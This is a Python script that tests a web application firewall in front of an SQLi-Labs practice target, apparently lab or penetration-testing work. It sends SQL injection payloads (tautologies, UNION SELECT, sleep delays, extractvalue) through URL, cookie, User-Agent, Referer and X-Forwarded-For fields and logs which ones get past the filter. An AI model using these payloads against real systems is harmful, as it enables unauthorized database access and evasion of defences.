#!/usr/bin/env python3
"""Current-state WAF probe for the SQLi-Labs lab target.

Focus: what the WAF still misses *now*. Fixed bypasses are intentionally
not re-tested here.

Outputs: report/current_evidence.txt and report/current_evidence.json
"""
import json
import re
import urllib.error
import urllib.request

BASE = "http://192.168.140.172"
OUT_TXT = "/root/Desktop/baji/report/current_evidence.txt"
OUT_JSON = "/root/Desktop/baji/report/current_evidence.json"


def request(method="GET", path="/sql/sql/Less-1/", query="", data=None, headers=None):
    url = BASE + path + (("?" + query) if query else "")
    hdrs = {"User-Agent": "curl/8.22.0"}
    if headers:
        hdrs.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def summarize(status, body):
    blocked = "Request blocked by WAF" in body
    err = "You have an error in your SQL syntax" in body
    return {"status": status, "blocked": blocked, "sql_error": err}


LOGIN = dict(method="POST", path="/sql/sql/Less-19/",
             data="uname=Dumb&passwd=Dumb&submit=Submit")

CASES = [
    # (group, name, kwargs)
    ("URL", "benign", dict(query="id=1")),
    ("URL", "single_quote", dict(query="id=1%27")),
    ("URL", "quote_space", dict(query="id=1%27%20")),
    ("URL", "and_1_eq_1", dict(query="id=1%20and%201=1")),
    ("URL", "union_select", dict(query="id=-1%20union%20select%201,2,3")),
    ("URL", "double_pipe", dict(query="id=1%27%7C%7C%27a%27=%27a")),
    ("URL", "single_pipe", dict(query="id=1%7C1")),
    ("URL", "order_by", dict(query="id=1%20order%20by%204")),
    ("Cookie", "benign", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1"})),
    ("Cookie", "single_quote", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1'"})),
    ("Cookie", "classic", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1' or 1=1-- -"})),
    ("Cookie", "double_pipe", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1'||'a'='a"})),
    ("UA", "classic", dict(query="id=1", headers={"User-Agent": "1' or 1=1-- -"})),
    ("Referer", "or_1_eq_1", dict(**LOGIN, headers={"Referer": "http://x/1' or 1=1-- -"})),
    ("Referer", "and_1_eq_1", dict(**LOGIN, headers={"Referer": "http://x/1' and 1=1-- -"})),
    ("Referer", "union_select", dict(**LOGIN, headers={"Referer": "http://x/1' union select 1-- -"})),
    ("Referer", "and_sleep", dict(**LOGIN, headers={"Referer": "http://x/1' and sleep(3)-- -"})),
    ("Referer", "extractvalue", dict(**LOGIN, headers={"Referer": "http://x/1' and extractvalue(1,version())-- -"})),
    ("Referer", "double_pipe", dict(**LOGIN, headers={"Referer": "http://x/1'||'a'='a"})),
    ("Referer", "or_with_browser_ua", dict(**LOGIN, headers={
        "Referer": "http://x/1' or 1=1-- -",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    })),
    ("XFF", "classic", dict(query="id=1", headers={"X-Forwarded-For": "1' or 1=1-- -"})),
]


def main():
    rows = []
    for group, name, kw in CASES:
        st, body = request(**kw)
        info = summarize(st, body)
        info.update(group=group, case=name)
        rows.append(info)
        state = ("BLOCKED" if info["blocked"] else
                 ("SQL-ERROR" if info["sql_error"] else "PASS"))
        print(f"{group:8} {name:16} HTTP {st:<3} {state}")

    with open(OUT_TXT, "w") as fh:
        fh.write("# Current WAF probe\n\n")
        for r in rows:
            state = ("BLOCKED" if r["blocked"] else
                     ("SQL-ERROR" if r["sql_error"] else "PASS"))
            fh.write(f"{r['group']:8} {r['case']:16} HTTP {r['status']:<3} {state}\n")
    with open(OUT_JSON, "w") as fh:
        json.dump(rows, fh, indent=2)
    print("\nwritten:", OUT_TXT)


if __name__ == "__main__":
    main()